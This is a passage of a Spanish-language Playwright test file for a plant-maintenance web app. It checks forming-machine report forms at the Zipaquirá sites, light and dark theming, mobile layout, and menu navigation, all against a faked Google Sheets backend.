        pct: Number(tarjetas[0]?.querySelector('.cap-barra')?.getAttribute('aria-valuenow')),
        primeraPestana: tarjetas[0]?.querySelector('.cap-tabla tbody td')?.textContent,
      };
    });
    const leidasCapacidad = fake.peticiones.slice(antesCapacidad).map(x => x.ruta).join(' ');
    check('Capacidad: mide operaciones, inventario y proyectos (y al final, el archivo anual); la pestaña más pesada, sus filas con datos y el ritmo',
      cap.tarjetas.length === 3 && cap.archivoAnualAlFinal && /^Operaciones — /.test(cap.tarjetas[0]) && /^Inventario — /.test(cap.tarjetas[1]) && /^Proyectos/.test(cap.tarjetas[2])
      // 42 reportes por día × 85 columnas (con las 2 de los valores fuera de rango).
      && cap.primeraPestana === 'ReporteCompresores' && /2\.520/.test(cap.operaciones) && /Crece unas 3\.570 celdas por día/.test(cap.operaciones)
      && /filas vacías/.test(cap.operaciones) && cap.pct >= 2 && cap.pct < 10 && /Movimientos/.test(cap.inventario),
      { ...cap, operaciones: cap.operaciones.slice(0, 300) });
    check('Capacidad: no lee la celda de la clave de la sede (Config)', !/Config/.test(leidasCapacidad), leidasCapacidad.slice(0, 200));
    check('Reportes técnicos y capacidad: sin errores de JS', errs.length === 0, errs.slice(0, 2));
    await ctx.close();
  }
  {
    // Reportes → Máquinas de Formación (Zipaquirá): máquina, referencia de
    // botella, sección (de la lista de esa máquina: E1 12, E2 8, E3 y E4 10,
    // las F 12), cavidades y velocidad.
    const fake = sheetsEnMemoria();
    const ctx = await b.newContext({ timezoneId: 'America/Bogota' });
    await ctx.route('**/*.workers.dev/**', r => r.fulfill({ status: 404, contentType: 'application/json', body: '{"ok":false}' }));
    await ctx.route('**/sheets/v4/**', fake.route);
    const p = await ctx.newPage();
    const errs = []; p.on('pageerror', e => errs.push(String(e)));
    await p.clock.install({ time: new Date('2026-10-16T09:15:00-05:00') });
    await p.goto(BASE, { waitUntil: 'load' });
    await p.waitForTimeout(500);
    const r = await p.evaluate(async () => {
      const espera = ms => new Promise(x => setTimeout(x, ms));
      const avisos = []; window.alert = m => avisos.push(String(m));
      googleAccessToken = 'SESS.x'; usuarioRol = 'operario'; operacionAutenticada = true;
      currentUser = { name: 'Técnico Uno', email: 't@x' };
      const tab = () => document.getElementById('cronTabFormacion');
      operacionActual = 'zipaquira2'; showPanel('cronograma'); await espera(200);
      const out = { visibleZipa2: tab().style.display !== 'none' };
      operacionActual = 'zipaquira'; showPanel('cronograma'); await espera(200);
      out.visibleZipa = tab().style.display !== 'none';
      out.alLado = document.getElementById('cronTabCompresores').nextElementSibling === tab();
      cronMostrarSubTab('formacion'); await espera(500);
      const elegir = async (id, v) => { const el = document.getElementById(id); el.value = v; el.dispatchEvent(new Event('change')); await espera(20); };
      out.maquinas = [...document.querySelectorAll('#rmf_maquina option')].map(o => o.value).filter(Boolean).join(',');
      out.cavidades = [...document.querySelectorAll('#rmf_cavidades option')].map(o => o.value).filter(Boolean).join(',');
      out.seccionSinMaquina = document.getElementById('rmf_seccion').disabled;
      out.hora = document.getElementById('rmf_hora').value;
      const secciones = async m => { await elegir('rmf_maquina', m); const el = document.getElementById('rmf_seccion'); return el.tagName === 'SELECT' ? [...el.options].filter(o => o.value).length : el.tagName; };
      out.secciones = {};
      for (const m of ['E1', 'E2', 'E3', 'E4', 'F1', 'F2', 'F3']) out.secciones[m] = await secciones(m);
      out.seccionesF = [...document.querySelectorAll('#rmf_seccion option')].map(o => o.value).filter(Boolean).join(',');
      // En Zipaquirá las cavidades no dependen de la máquina: 1 a 3, sin elegir.
      out.cavidadesF3 = [...document.querySelectorAll('#rmf_cavidades option')].map(o => o.value).filter(Boolean).join(',') + '|' + document.getElementById('rmf_cavidades').value;
      // Faltan datos
      await elegir('rmf_tecnico', TECNICOS_REPORTE_MAQUINAS_FORMACION[0]);
      await guardarReporteMaquinasFormacion();
      out.falta = document.getElementById('rmf_msg').textContent;
      // F1, sección 7
      await elegir('rmf_maquina', 'F1');
      document.getElementById('rmf_referencia').value = 'BOT-355 ÁMBAR';
      await elegir('rmf_seccion', '7');
      await elegir('rmf_cavidades', '2');
      document.getElementById('rmf_velocidad').value = '65';
      await guardarReporteMaquinasFormacion(); await espera(200);
      out.msg = document.getElementById('rmf_msg').textContent;
      out.tecnicoQueda = document.getElementById('rmf_tecnico').value;
      // E3, sección 5 de su lista
      await elegir('rmf_maquina', 'E3');
      document.getElementById('rmf_referencia').value = 'BOT-200';
      await elegir('rmf_seccion', '5');
      await elegir('rmf_cavidades', '3');
      document.getElementById('rmf_velocidad').value = '70 bpm';
      await guardarReporteMaquinasFormacion(); await espera(200);
      document.getElementById('rmf_filtroDesde').value = '2026-10-16'; renderTablaReportesMaquinasFormacion();
      out.tabla = [...document.querySelectorAll('#rmf_tablaWrap tbody tr')].map(tr => [...tr.children].slice(3, 6).map(td => td.textContent.trim()).join('/'));
      out.vista = _construirHtmlReporteMaquinasFormacion(allReportesMaquinasFormacion.find(x => x.Maquina === 'F1'));
      out.avisos = avisos;
      return out;
    });
    const filas = fake.hoja(await p.evaluate(() => GOOGLE_CONFIG.spreadsheetId), 'ReporteMaquinasFormacion');
    const enc = filas[0] || [];
    const fila = m => (filas.find(f => f[enc.indexOf('Maquina')] === m) || []);
    const val = (m, c) => fila(m)[enc.indexOf(c)];
    check('Máquinas de Formación: pestaña en Zipaquirá y Zipaquirá 2, justo al lado de Reporte Compresores',
      r.visibleZipa && r.visibleZipa2 && r.alLado, { zipa: r.visibleZipa, zipa2: r.visibleZipa2, alLado: r.alLado });
    check('Máquinas de Formación: E1–E4 y F1–F3, cavidades 1–3; secciones E1 12, E2 8, E3 10, E4 10 y las F 12',
      r.maquinas === 'E1,E2,E3,E4,F1,F2,F3' && r.cavidades === '1,2,3' && r.seccionSinMaquina && r.hora === '09:15'
      && JSON.stringify(r.secciones) === JSON.stringify({ E1: 12, E2: 8, E3: 10, E4: 10, F1: 12, F2: 12, F3: 12 })
      && r.seccionesF === '1,2,3,4,5,6,7,8,9,10,11,12' && r.cavidadesF3 === '1,2,3|',
      { maquinas: r.maquinas, cavidades: r.cavidades, secciones: r.secciones, seccionesF: r.seccionesF, hora: r.hora, cavidadesF3: r.cavidadesF3 });
    check('Máquinas de Formación: pide lo que falta y guarda máquina, referencia, sección, cavidades y velocidad',
      /^Falta la referencia de botella, la sección, las cavidades y la velocidad\.$/.test(r.falta) && /F1 guardado/.test(r.msg) && r.tecnicoQueda !== ''
      && val('F1', 'ReferenciaBotella') === 'BOT-355 ÁMBAR' && val('F1', 'Seccion') === '7' && val('F1', 'Cavidades') === '2' && val('F1', 'Velocidad') === '65'
      && val('F1', 'Fecha') === '2026-10-16' && val('E3', 'Seccion') === '5' && val('E3', 'Velocidad') === '70 bpm'
      && r.tabla.length === 2 && r.tabla.includes('F1/7/BOT-355 ÁMBAR') && /Referencia de botella/.test(r.vista) && /BOT-355 ÁMBAR/.test(r.vista),
      { falta: r.falta, msg: r.msg, tabla: r.tabla, F1: fila('F1') });
    check('Máquinas de Formación: sin errores de JS ni avisos', errs.length === 0 && r.avisos.length === 0, { errs: errs.slice(0, 2), avisos: r.avisos });
    await ctx.close();
  }
  {
    // Máquinas de Formación en Zipaquirá 2: sus máquinas B1–B3 y D0–D3, cada
    // una con sus secciones; las cavidades, del 1 al 3 en todas, sin elegir.
    const fake = sheetsEnMemoria();
    const ctx = await b.newContext({ timezoneId: 'America/Bogota' });
    await ctx.route('**/*.workers.dev/**', r => r.fulfill({ status: 404, contentType: 'application/json', body: '{"ok":false}' }));
    await ctx.route('**/sheets/v4/**', fake.route);
    const p = await ctx.newPage();
    const errs = []; p.on('pageerror', e => errs.push(String(e)));
    await p.clock.install({ time: new Date('2026-11-19T10:05:00-05:00') });
    await p.goto(BASE, { waitUntil: 'load' });
    await p.waitForTimeout(500);
    const r = await p.evaluate(async () => {
      const espera = ms => new Promise(x => setTimeout(x, ms));
      const avisos = []; window.alert = m => avisos.push(String(m));
      googleAccessToken = 'SESS.x'; usuarioRol = 'operario'; operacionAutenticada = true;
      currentUser = { name: 'Técnico Dos', email: 't2@x' };
      operacionActual = 'zipaquira2'; GOOGLE_CONFIG.spreadsheetId = OPERACIONES.zipaquira2.spreadsheetId;
      showPanel('cronograma'); await espera(200);
      cronMostrarSubTab('formacion'); await espera(500);
      const elegir = async (id, v) => { const el = document.getElementById(id); el.value = v; el.dispatchEvent(new Event('change')); await espera(20); };
      const valores = id => [...document.querySelectorAll('#' + id + ' option')].map(o => o.value).filter(Boolean).join(',');
      const out = { maquinas: valores('rmf_maquina'), tecnicos: valores('rmf_tecnico'), porMaquina: {} };
      for (const m of ['B1', 'B2', 'B3', 'D0', 'D1', 'D2', 'D3']) {
        await elegir('rmf_maquina', m);
        out.porMaquina[m] = document.querySelectorAll('#rmf_seccion option[value]:not([value=""])').length + ' secc / cav ' + valores('rmf_cavidades') + ' → ' + document.getElementById('rmf_cavidades').value;
      }
      // Guardar un reporte de D0 con 3 cavidades.
      await elegir('rmf_tecnico', 'Otras'); document.getElementById('rmf_tecnicoOtroWrap').style.display = '';
      document.getElementById('rmf_tecnicoOtro').value = 'Yesid Ulloa';
      await elegir('rmf_maquina', 'D0');
      document.getElementById('rmf_referencia').value = 'BOT-500';
      await elegir('rmf_seccion', '11');
      await elegir('rmf_cavidades', '3');
      document.getElementById('rmf_velocidad').value = '58';
      await guardarReporteMaquinasFormacion(); await espera(300);
      out.msg = document.getElementById('rmf_msg').textContent;
      out.trasGuardar = valores('rmf_cavidades') + ' → ' + document.getElementById('rmf_cavidades').value;
      out.avisos = avisos;
      return out;
    });
    const filas = fake.hoja(await p.evaluate(() => OPERACIONES.zipaquira2.spreadsheetId), 'ReporteMaquinasFormacion');
    const enc = filas[0] || [];
    const d0 = filas.find(f => f[enc.indexOf('Maquina')] === 'D0') || [];
    const v = c => d0[enc.indexOf(c)];
    check('Máquinas de Formación Zipaquirá 2: B1–B3 y D0–D3 con sus secciones (B1 10, B2 8, B3 10, D0 12, D1 12, D2 12, D3 10) y cavidades del 1 al 3 en todas, sin elegir',
      r.maquinas === 'B1,B2,B3,D0,D1,D2,D3' && JSON.stringify(r.porMaquina) === JSON.stringify({
        B1: '10 secc / cav 1,2,3 → ', B2: '8 secc / cav 1,2,3 → ', B3: '10 secc / cav 1,2,3 → ', D0: '12 secc / cav 1,2,3 → ',
        D1: '12 secc / cav 1,2,3 → ', D2: '12 secc / cav 1,2,3 → ', D3: '10 secc / cav 1,2,3 → ' }),
      { maquinas: r.maquinas, porMaquina: r.porMaquina });
    check('Máquinas de Formación Zipaquirá 2: guarda en la hoja de Zipaquirá 2 y el formulario queda limpio',
      /D0 guardado/.test(r.msg) && v('Seccion') === '11' && v('Cavidades') === '3' && v('Velocidad') === '58' && v('Tecnico') === 'Otras' && v('TecnicoOtro') === 'Yesid Ulloa'
      && v('Fecha') === '2026-11-19' && r.trasGuardar === '1,2,3 → ' && errs.length === 0 && r.avisos.length === 0,
      { msg: r.msg, d0, trasGuardar: r.trasGuardar, errs: errs.slice(0, 2), avisos: r.avisos });
    await ctx.close();
  }
  {
    // Aspecto: logo sin fondo (claro y oscuro) en el encabezado, el login y
    // los documentos; colores de estado y del Plan que siguen el tema; en
    // celular, encabezado de una fila con la cuenta en el menú lateral.
    const nuevo = async vp => {
      const ctx = await b.newContext({ viewport: vp, timezoneId: 'America/Bogota' });
      await ctx.route('**/*.workers.dev/**', r => r.fulfill({ status: 404, contentType: 'application/json', body: '{"ok":false}' }));
      await ctx.route('**/sheets/v4/**', sheetsEnMemoria().route);
      const p = await ctx.newPage();
      const errs = []; p.on('pageerror', e => errs.push(String(e)));
      await p.clock.install({ time: new Date('2026-10-16T09:15:00-05:00') });
      await p.goto(BASE, { waitUntil: 'load' });
      await p.waitForTimeout(500);
      return { ctx, p, errs };
    };
    const pc = await nuevo({ width: 1366, height: 900 });
    const r = await pc.p.evaluate(async () => {
      const espera = ms => new Promise(x => setTimeout(x, ms));
      const out = {};
      const raiz = () => getComputedStyle(document.documentElement);
      const dataDe = v => (/url\(\s*['"]?([^'")\s]+)/.exec(raiz().getPropertyValue(v)) || [])[1] || '';
      const claro = dataDe('--logo-claro'), oscuro = dataDe('--logo-oscuro');
      out.logos = claro.startsWith('data:image/png;base64,') && oscuro.startsWith('data:image/png;base64,') && claro !== oscuro;
      out.sinJpeg = !document.documentElement.outerHTML.includes('data:image/jpeg');
      // Login: el logo arriba en la tarjeta, la tarjeta más ancha y el título
      // con corte parejo. Que quepa en una línea depende de la letra del
      // equipo (Segoe UI, Roboto…); en el servidor de pruebas hay otra más
      // ancha, así que se revisa el ancho y el corte, no el número de líneas.
      const tarjeta = document.querySelector('#loginOverlay .login-tarjeta');
      const logoLogin = tarjeta.querySelector('.login-logo');
      out.loginLogo = !!logoLogin && getComputedStyle(logoLogin).backgroundImage.includes(claro.slice(-40)) && logoLogin.getBoundingClientRect().width >= 200;
      const h2 = tarjeta.querySelector('h1'); // el título del ingreso es de nivel 1 (auditoría de accesibilidad A4)
      const csH2 = getComputedStyle(h2);
      out.tarjetaAncha = Math.round(tarjeta.getBoundingClientRect().width) === 440;
      out.tituloParejo = /balance/.test(csH2.textWrap || '') || csH2.textWrapStyle === 'balance';
      document.getElementById('loginOverlay').remove();
      const encabezado = () => getComputedStyle(document.querySelector('.header-logo-img')).backgroundImage;
      out.encabezadoClaro = encabezado().includes(claro.slice(-40));
      // Documento de la orden dentro de la app y en el visor (hoja blanca).
      const enApp = document.createElement('div'); enApp.innerHTML = _encabezadoPdfHtml('Orden de Trabajo', 'Prueba');
      const visor = document.createElement('div'); visor.className = 'visor-doc-hoja'; visor.innerHTML = _encabezadoPdfHtml('Orden de Trabajo', 'Prueba');
      document.body.append(enApp, visor);
      const muestra = css => { const s = document.createElement('span'); s.style.cssText = css; document.body.appendChild(s); const c = getComputedStyle(s); const v = [c.backgroundColor, c.color]; s.remove(); return v.join(' / '); };
      const timer = document.createElement('span'); timer.className = 'cron-timer'; timer.setAttribute('data-hora', '06:00'); document.body.appendChild(timer);
      out.claro = {
        peligro: muestra('background:var(--estado-peligro-bg);color:var(--estado-peligro-tx)'),
        pmVerde: muestra('background:var(--pm-verde)').split(' / ')[0],
      };
      // Modo oscuro
      alternarTema(); await espera(50);
      out.encabezadoOscuro = encabezado().includes(oscuro.slice(-40));
      out.pdfSiempreClaro = getLogoDataUrl() === claro && enApp.querySelector('img.logo-doc').getAttribute('src') === claro;
      out.docOscuroEnApp = getComputedStyle(enApp.querySelector('img.logo-doc')).content.includes(oscuro.slice(-40));
      out.docClaroEnVisor = getComputedStyle(visor.querySelector('img.logo-doc')).content === 'normal';
      _actualizarCronometrosCheckpoints();
      out.timer = timer.textContent + ' | ' + timer.style.background + ' | ' + getComputedStyle(timer).backgroundColor;
      out.oscuro = {
        peligro: muestra('background:var(--estado-peligro-bg);color:var(--estado-peligro-tx)'),
        pmVerde: muestra('background:var(--pm-verde)').split(' / ')[0],
      };
      alternarTema(); await espera(50);
      // En computador la cuenta sigue en el encabezado, no en el menú.
      googleAccessToken = 'SESS.x'; usuarioRol = 'admin'; currentUser = { name: 'Ana Prueba', initials: 'AP', email: 'a@x' };
      _aplicarRolUI();
      out.cuentaEnMenuPc = getComputedStyle(document.querySelector('#sidebarOperaciones .sidebar-cuenta')).display;
      out.botonesPc = ['btnTema', 'btnSalir'].map(id => getComputedStyle(document.getElementById(id)).display).join(',');
      return out;
    });
    check('Aspecto: el logo va sin fondo (PNG claro y oscuro) y ya no queda el JPEG con fondo blanco', r.logos && r.sinJpeg, { logos: r.logos, sinJpeg: r.sinJpeg });
    check('Aspecto: el login muestra el logo arriba, la tarjeta más ancha y el título con corte parejo', r.loginLogo && r.tarjetaAncha && r.tituloParejo,
      { loginLogo: r.loginLogo, tarjetaAncha: r.tarjetaAncha, tituloParejo: r.tituloParejo });
    check('Aspecto: el encabezado cambia al logo oscuro en modo oscuro; los documentos y el PDF siguen con el claro',
      r.encabezadoClaro && r.encabezadoOscuro && r.pdfSiempreClaro && r.docOscuroEnApp && r.docClaroEnVisor,
      { encabezadoClaro: r.encabezadoClaro, encabezadoOscuro: r.encabezadoOscuro, pdf: r.pdfSiempreClaro, docApp: r.docOscuroEnApp, visor: r.docClaroEnVisor });
    check('Aspecto: en oscuro los colores de estado, el Plan y la tarjeta de Actividades no quedan como parches claros',
      r.claro.peligro === 'rgb(253, 232, 232) / rgb(185, 28, 28)' && r.claro.pmVerde === 'rgb(198, 224, 180)'
      && r.oscuro.peligro === 'rgba(239, 107, 97, 0.15) / rgb(242, 139, 130)' && /^rgba\(112, 173, 71/.test(r.oscuro.pmVerde)
      && /Tiempo agotado \| var\(--estado-peligro-bg\) \| rgba\(239, 107, 97/.test(r.timer),
      { claro: r.claro, oscuro: r.oscuro, timer: r.timer });
    check('Aspecto: en computador "Oscuro" y "Salir" siguen en el encabezado', r.cuentaEnMenuPc === 'none' && !r.botonesPc.includes('none'), { menu: r.cuentaEnMenuPc, botones: r.botonesPc });
    await pc.ctx.close();

    const cel = await nuevo({ width: 390, height: 844 });
    const m = await cel.p.evaluate(async () => {
      const espera = ms => new Promise(x => setTimeout(x, ms));
      document.getElementById('loginOverlay')?.remove();
      googleAccessToken = 'SESS.x'; usuarioRol = 'admin'; operacionAutenticada = true;
      currentUser = { name: 'Ana Prueba', initials: 'AP', email: 'a@x' };
      document.getElementById('userName').textContent = currentUser.name;
      document.getElementById('userInitials').textContent = currentUser.initials;
      _aplicarRolUI(); mostrarIndicadorStorage(true);
      const out = {};
      out.altoEncabezado = Math.round(document.querySelector('.app-header').getBoundingClientRect().height);
      out.ocultos = ['btnTema', 'btnSalir', 'userName', 'userRol'].map(id => getComputedStyle(document.getElementById(id)).display).join(',');
      const ind = document.getElementById('storageIndicator');
      out.conexion = ind.title + ' | ' + Math.round(ind.getBoundingClientRect().width);
      toggleSidebarMovil(true); await espera(350);
      const cuenta = document.querySelector('#sidebarOperaciones .sidebar-cuenta');
      out.cuenta = cuenta.innerText.replace(/\s+/g, ' ').trim();
      cuenta.querySelector('button[data-onclick="alternarTema()"]').click(); await espera(50);
      out.temaTrasMenu = document.documentElement.getAttribute('data-theme');
      toggleSidebarMovil(true); await espera(350);
      out.cuentaOscuro = cuenta.isConnected ? document.querySelector('#sidebarOperaciones .sidebar-cuenta').innerText.replace(/\s+/g, ' ').trim() : '';
      out.anchoPagina = document.documentElement.scrollWidth;
      return out;
    });
    check('Aspecto (celular): el encabezado va en una fila; "Oscuro", "Salir" y el nombre salen de él y la conexión queda como punto',
      m.altoEncabezado <= 60 && m.ocultos === 'none,none,none,none' && /^Google Sheets conectado \| \d+$/.test(m.conexion) && Number(m.conexion.split('| ')[1]) <= 12
      && m.anchoPagina <= 390, m);
    check('Aspecto (celular): el menú lateral trae el usuario, el cambio de tema y "Salir"',
      /^AP Ana Prueba admin Modo oscuro Salir$/i.test(m.cuenta) && m.temaTrasMenu === 'dark' && /Modo claro Salir$/.test(m.cuentaOscuro), m);
    check('Aspecto: sin errores de JS', pc.errs.length === 0 && cel.errs.length === 0, { pc: pc.errs.slice(0, 2), cel: cel.errs.slice(0, 2) });
    await cel.ctx.close();
  }
  {
    // Orden y navegación: Reportes en dos grupos, el mismo encabezado en
    // cada sección, una sola acción principal y las herramientas plegadas al
    // final del menú.
    const nuevo = async vp => {
      const ctx = await b.newContext({ viewport: vp, timezoneId: 'America/Bogota' });
      await ctx.route('**/*.workers.dev/**', r => r.fulfill({ status: 404, contentType: 'application/json', body: '{"ok":false}' }));
      await ctx.route('**/sheets/v4/**', sheetsEnMemoria().route);
      const p = await ctx.newPage();
      const errs = []; p.on('pageerror', e => errs.push(String(e)));
      await p.goto(BASE, { waitUntil: 'load' });
      await p.waitForTimeout(500);
      await p.evaluate(() => {
        document.getElementById('loginOverlay')?.remove();
        googleAccessToken = 'SESS.x'; usuarioRol = 'admin'; operacionAutenticada = true; operacionActual = 'zipaquira';
        currentUser = { name: 'Ana Prueba', initials: 'AP', email: 'a@x' };
        _aplicarRolUI();
      });
      return { ctx, p, errs };
    };
    const pc = await nuevo({ width: 1366, height: 900 });
    const r = await pc.p.evaluate(async () => {
      const espera = ms => new Promise(x => setTimeout(x, ms));
      const out = {};
      const pestanas = id => [...document.querySelectorAll(`#${id} .inv-subtab`)].map(b => b.dataset.crontab).join(',');
      showPanel('cronograma'); await espera(200);
      out.turno = pestanas('cronGrupoTurno');
      out.tecnicos = pestanas('cronGrupoTecnicos');
      out.nombresTecnicos = [...document.querySelectorAll('#cronGrupoTecnicos .inv-subtab')].map(b => b.textContent.trim()).join(' | ');
      out.tecnicosZipa = getComputedStyle(document.getElementById('cronGrupoTecnicos')).display;
      operacionActual = 'soacha'; showPanel('cronograma'); await espera(200);
      out.tecnicosSoacha = getComputedStyle(document.getElementById('cronGrupoTecnicos')).display;
      // Las pestañas que se ven en cada sede.
      const visibles = id => [...document.querySelectorAll(`#${id} .inv-subtab`)].filter(b => getComputedStyle(b).display !== 'none').map(b => b.dataset.crontab).join(',');
      out.visiblesSoacha = visibles('cronGrupoTurno');
      operacionActual = 'peru'; showPanel('cronograma'); await espera(300);
      out.visiblesPeru = visibles('cronGrupoTurno') + ' | ' + visibles('cronGrupoTecnicos');
      cronMostrarSubTab('observaciones'); await espera(300);
      out.observacionesPeru = document.getElementById('cronSub-observaciones').classList.contains('active') && !!document.getElementById('obs_operario');
      cronMostrarSubTab('condiciones'); await espera(300);
      out.condicionesPeru = document.getElementById('cronSub-condiciones').classList.contains('active');
      operacionActual = 'zipaquira';
      // Encabezado común en cada sección
      const secciones = ['nueva', 'pendientes', 'realizadas', 'lista', 'dashboard', 'novedades', 'historico', 'cronograma', 'variables', 'inventario', 'empalme', 'planmantenimiento'];
      out.sinEncabezado = secciones.filter(k => {
        const h = document.querySelector(`#panel-${k} .seccion-encabezado .seccion-titulo`);
        return !h || !h.querySelector('svg') || !h.textContent.trim();
      }).join(',');
      // Pendientes: "Completar" es la principal y "Realizada" va con borde.
      try { await showPanel('pendientes'); } catch (e) {}
      await espera(300);
      allOrdenes = [{ id: 'P1', NumeroOrden: 'OT-P1', Title: 'Fuga', Estado: 'Pendiente', Equipo: 'CA1' }];
      renderPendientes(); await espera(150);
      const acciones = [...document.querySelectorAll('#pendientesContainer .item-actions .btn')];
      out.accionesPendiente = acciones.map(b => b.textContent.trim() + ':' + ['btn-primary', 'btn-success', 'btn-borde-ok', 'btn-ghost'].filter(c => b.classList.contains(c)).join('')).join(' | ');
      // Editor: "Guardar cambios" no es verde; la principal es "Marcar como Realizada".
      const guardar = document.querySelector('#subpanel-pend-editor [data-onclick="guardarEdicion()"]');
      out.guardarAdmin = getComputedStyle(guardar).backgroundImage === 'none' && getComputedStyle(guardar).color !== getComputedStyle(document.documentElement).getPropertyValue('--accent2').trim()
        && guardar.classList.contains('btn-ghost') && document.querySelector('#subpanel-pend-editor [data-onclick="guardarCierre()"]').classList.contains('btn-success');
      // Menú: las herramientas van plegadas al final.
      renderSidebarOperaciones();
      const menu = document.getElementById('sidebarOperaciones');
      out.herramientasPlegadas = !menu.querySelector('[data-onclick="repararHoja()"]') && !menu.querySelector('[data-onclick="limpiarCacheLocal()"]');
      const grupo = menu.querySelector('[data-grupo="herramientas"]');
      out.grupoAlFinal = !!grupo && [...menu.querySelectorAll('[data-grupo]')].pop() === grupo;
      grupo.click(); await espera(50);
      out.herramientasAbiertas = ['repararHoja()', 'abrirCapacidadHojas()', 'limpiarCacheLocal()'].every(f => menu.querySelector(`[data-onclick="${f}"]`));
      out.notificacionesArriba = menu.innerText.indexOf('Notificaciones') >= 0 && menu.innerText.indexOf('Notificaciones') < menu.innerText.indexOf('Nueva Orden');
      // El operario: sin "Marcar como Realizada", "Guardar cambios" es la principal.
      usuarioRol = 'operario'; _aplicarRolUI();
      out.guardarOperario = /linear-gradient/.test(getComputedStyle(guardar).backgroundImage);
      usuarioRol = 'admin'; _aplicarRolUI();
      return out;
    });
    check('Orden: Reportes en dos grupos (Turno y Reportes técnicos); los técnicos solo en Zipaquirá y sin repetir "Reporte"',
      r.turno === 'entregasala,temporal,dashboard,observaciones,condiciones,herramienta'
      && r.tecnicos === 'compresores,formacion,secadores,drycoolers,decorado,emergencia,presiondrycooler,z1vac,z1vib,z1vdr,z1ter'
      && !/Reporte /.test(r.nombresTecnicos) && r.tecnicosZipa !== 'none' && r.tecnicosSoacha === 'none', r);
    check('Reportes de Perú: Observaciones y Condiciones Inseguras (además de Actividades Temporales y Dashboard) y sus reportes técnicos; Soacha sigue sin ellas',
      r.visiblesPeru === 'temporal,dashboard,observaciones,condiciones | compresores,formacion,larr,lsec,ldry,lrec,ldec,leme,lvac' && r.observacionesPeru && r.condicionesPeru
      && r.visiblesSoacha === 'temporal,dashboard', { peru: r.visiblesPeru, soacha: r.visiblesSoacha, obs: r.observacionesPeru, cond: r.condicionesPeru });
    check('Orden: todas las secciones arrancan con el mismo encabezado (título con ícono)', r.sinEncabezado === '', r.sinEncabezado);
    check('Orden: una sola acción principal en las pendientes y en el editor',
      r.accionesPendiente === 'Ver:btn-ghost | Realizada:btn-borde-ok | Completar:btn-primary' && r.guardarAdmin && r.guardarOperario,
      { acciones: r.accionesPendiente, guardarAdmin: r.guardarAdmin, guardarOperario: r.guardarOperario });
    check('Orden: Reparar hoja, Capacidad y Limpiar caché van plegadas en "Herramientas", al final del menú',
      r.herramientasPlegadas && r.grupoAlFinal && r.herramientasAbiertas && r.notificacionesArriba, r);
    const enPc = await pc.p.evaluate(async () => {
      abrirInventario('zipaquira'); await new Promise(x => setTimeout(x, 200));
      const f = document.querySelector('#panel-inventario .subtabs'), cs = getComputedStyle(f);
      return { desliza: f.scrollWidth > f.clientWidth, mascara: cs.maskImage || cs.webkitMaskImage, clases: f.className };
    });
    check('Subpestañas (N-03, PC): en pantalla ancha se acomodan en filas, sin deslizar ni difuminar',
      !enPc.desliza && enPc.mascara === 'none' && /^subtabs\b/.test(enPc.clases) && !/\bmas-/.test(enPc.clases), enPc);
    await pc.ctx.close();

    const cel = await nuevo({ width: 390, height: 844 });
    const m = await cel.p.evaluate(async () => {
      const espera = ms => new Promise(x => setTimeout(x, ms));
      const out = {};
      showPanel('cronograma'); await espera(200);
      const fila = document.querySelector('#cronGrupoTecnicos .cron-grupo-tabs');
      out.mosaico = new Set([...fila.querySelectorAll('.inv-subtab')].filter(b => b.offsetWidth).map(b => b.offsetLeft)).size + ' columnas, ' + (fila.scrollWidth > fila.clientWidth ? 'se desliza' : 'sin deslizar');
      cronMostrarSubTab('presiondrycooler'); await espera(50);
      out.barra = document.querySelector('.portada-volver').offsetHeight + ' ' + document.getElementById('cronBarraNombre').textContent + ' ' + fila.offsetWidth;
      out.anchoPagina = document.documentElement.scrollWidth;
      // Realizadas: la acción va debajo del título, que no se parte en tres líneas.
      showPanel('realizadas'); await espera(100);
      const h2 = document.querySelector('#panel-realizadas .seccion-titulo'), acc = document.querySelector('#panel-realizadas .seccion-acciones');
      out.accionDebajo = acc.getBoundingClientRect().top >= h2.getBoundingClientRect().bottom - 1;
      out.tituloAncho = Math.round(h2.getBoundingClientRect().width) >= Math.round(h2.parentElement.getBoundingClientRect().width) - 1;
      // Tocar un grupo del menú lo despliega sin cerrar el menú.
      toggleSidebarMovil(true); await espera(300);
      const sb = document.getElementById('sidebarOperaciones');
      sb.querySelector('[data-grupo="herramientas"]').click(); await espera(50);
      out.menuSigueAbierto = sb.classList.contains('abierto') && !!sb.querySelector('[data-onclick="limpiarCacheLocal()"]');
      sb.querySelector('[data-onclick="showPanel(\'pendientes\')"]')?.click(); await espera(50);
      out.opcionCierra = !sb.classList.contains('abierto');
      // N-03: donde no hay portada (el Empalme, el Plan de Zipaquirá 2), una
      // fila que se desliza, con la elegida a la vista y el borde difuminado
      // solo donde hay más.
      const estado = f => {
        const a = f.querySelector('.inv-subtab.active'), ft = f.getBoundingClientRect(), at = a.getBoundingClientRect();
        return new Set([...f.querySelectorAll('.inv-subtab')].filter(t => t.offsetWidth).map(t => t.offsetTop)).size + ' fila | '
          + ([...f.classList].filter(c => c.startsWith('mas-')).sort().join(',') || 'sin difuminar') + ' | ' + (at.left >= ft.left - 1 && at.right <= ft.right + 1 ? 'a la vista' : 'tapada');
      };
      operacionActual = 'zipaquira2'; showPanel('empalme'); await espera(300);
      const fi = document.querySelector('#panel-empalme .subtabs'), nombres = [...fi.querySelectorAll('.inv-subtab')].map(t => t.dataset.emptab);
      out.emp = [estado(fi)];
      for (const n of [nombres[1], nombres.at(-1)]) { empMostrarSubTab(n); await espera(50); out.emp.push(estado(fi)); }
      abrirPlanMantenimiento('zipaquira2'); await espera(200);
      pmMostrarSubTab('configinformes'); await espera(50);
      out.plan = estado(document.querySelector('#panel-planmantenimiento .subtabs'));
      out.anchoModulos = document.documentElement.scrollWidth;
      return out;
    });
    check('Orden (celular): los reportes se ven en un mosaico de tres columnas, sin deslizar; dentro de uno queda "‹ Reportes" con su nombre',
      m.mosaico === '3 columnas, sin deslizar' && m.barra === '44 Presión Drycooler 0' && m.anchoPagina <= 390, m);
    check('Orden (celular): en Realizadas la acción va debajo del título, que usa todo el ancho', m.accionDebajo && m.tituloAncho, m);
    check('Orden (celular): desplegar un grupo del menú no lo cierra; elegir una opción sí', m.menuSigueAbierto && m.opcionCierra, m);
    check('Subpestañas (N-03, celular): donde no hay portada son una fila que se desliza; la elegida queda a la vista y solo se difumina el borde por donde hay más',
      m.emp[0] === '1 fila | mas-der | a la vista' && /^1 fila \| mas-(der|izq|der,mas-izq) \| a la vista$/.test(m.emp[1]) && m.emp[2] === '1 fila | mas-izq | a la vista'
      && m.plan === '1 fila | sin difuminar | a la vista' && m.anchoModulos <= 390, { emp: m.emp, plan: m.plan, ancho: m.anchoModulos });
